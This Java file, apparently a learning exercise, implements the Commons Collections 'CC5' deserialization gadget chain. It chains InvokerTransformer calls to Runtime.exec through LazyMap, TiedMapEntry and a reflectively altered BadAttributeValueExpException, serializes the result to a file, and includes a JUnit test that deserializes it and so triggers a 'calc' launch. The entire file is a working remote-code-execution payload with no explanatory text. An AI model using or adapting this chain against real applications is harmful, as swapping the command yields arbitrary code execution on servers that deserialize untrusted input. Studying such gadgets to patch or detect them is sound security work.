package org.example;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import org.junit.Test;

import javax.management.BadAttributeValueExpException;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class CC5 {
    public static void main(String[] args) throws Exception {
        String[] execCmd = {"calc"};
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec",
                        new Class[]{String[].class},
                        new Object[]{execCmd})
        };

        Transformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap map = new HashMap();
        Map lazyMap = LazyMap.decorate(map, chainedTransformer);
//        lazyMap.get("hello");

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap,"abc");
//        tiedMapEntry.getValue();
//        System.out.println(tiedMapEntry);

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
        Class<? extends BadAttributeValueExpException> aClass = badAttributeValueExpException.getClass();
        Field val = aClass.getDeclaredField("val");
        val.setAccessible(true);
        val.set(badAttributeValueExpException,tiedMapEntry);

        serialization(badAttributeValueExpException);
    }

    public static void serialization(Object obj) throws Exception{
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.txt"));
        oos.writeObject(obj);
        oos.close();
    }

    @Test
    public void deserialization() throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("ser.txt"));
        ois.readObject();
    }
}
